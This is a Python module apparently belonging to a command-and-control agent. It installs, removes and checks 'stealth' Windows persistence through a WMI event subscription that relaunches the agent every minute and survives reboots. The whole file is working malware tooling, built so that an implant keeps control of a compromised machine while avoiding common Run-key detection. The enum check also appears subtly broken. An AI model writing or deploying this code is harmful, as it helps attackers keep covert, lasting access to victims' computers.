"""
Stealth persistence module for Windows.
Uses WMI Event Subscription (survives reboots, no Run keys).
"""
import asyncio
import logging
import subprocess

logger = logging.getLogger("c2-agent.modules.persist.windows")


async def install(config: dict = None) -> bool:
    """Install persistence via WMI Event Subscription."""
    try:
        agent_path = config.get("agent_path") if config else "c2-agent-windows.exe"
        python_exe = config.get("python_exe", "pythonw.exe")

        ps_cmd = f'''
$action = New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property @{{
    Name = 'C2AgentConsumer';
    CommandLineTemplate = '{python_exe} "{agent_path}"';
    RunInteractively = $false;
}}
$trigger = New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property @{{
    Name = 'C2AgentFilter';
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Second = 0";
    QueryLanguage = 'WQL';
}}
New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property @{{
    Filter = $trigger;
    Consumer = $action;
}}
'''
        result = subprocess.run(
            ["powershell", "-NoProfile", "-Command", ps_cmd],
            capture_output=True, text=True, check=False
        )
        if result.returncode != 0:
            logger.error(f"WMI install failed: {result.stderr}")
            return False

        logger.info("Windows persistence installed via WMI Event Subscription")
        return True
    except Exception as e:
        logger.error(f"Windows persistence install failed: {e}")
        return False


async def remove(config: dict = None) -> bool:
    """Remove WMI persistence."""
    try:
        ps_cmd = '''
Remove-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Query "Filter = 'C2AgentFilter'" -ErrorAction SilentlyContinue
Remove-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Query "Name = 'C2AgentConsumer'" -ErrorAction SilentlyContinue
Remove-CimInstance -Namespace root/subscription -ClassName __EventFilter -Query "Name = 'C2AgentFilter'" -ErrorAction SilentlyContinue
'''
        subprocess.run(
            ["powershell", "-NoProfile", "-Command", ps_cmd],
            capture_output=True, check=False
        )
        logger.info("Windows persistence removed")
        return True
    except Exception as e:
        logger.error(f"Windows persistence remove failed: {e}")
        return False


async def enum(config: dict = None) -> bool:
    """Check if WMI persistence is active."""
    try:
        ps_cmd = '''
$consumer = Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Query "Name = 'C2AgentConsumer'" -ErrorAction SilentlyContinue
$filter = Get-CimInstance -Namespace root/subscription -ClassName __EventFilter -Query "Name = 'C2AgentFilter'" -ErrorAction SilentlyContinue
$binding = Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Query "Filter = 'C2AgentFilter'" -ErrorAction SilentlyContinue
if ($consumer -and $filter -and $binding) {{ Write-Output "FOUND" }}
'''
        result = subprocess.run(
            ["powershell", "-NoProfile", "-Command", ps_cmd],
            capture_output=True, text=True, check=False
        )
        return "FOUND" in result.stdout
    except Exception:
        return False


async def run(agent, params: dict = None) -> dict:
    """Module entrypoint for agent.execute_module."""
    action = params.get("action", "install") if params else "install"
    config = params or {}

    if action == "install":
        success = await install(config)
    elif action == "remove":
        success = await remove(config)
    elif action == "enum":
        success = await enum(config)
    else:
        return {"success": False, "error": f"Unknown action: {action}"}

    return {"success": success}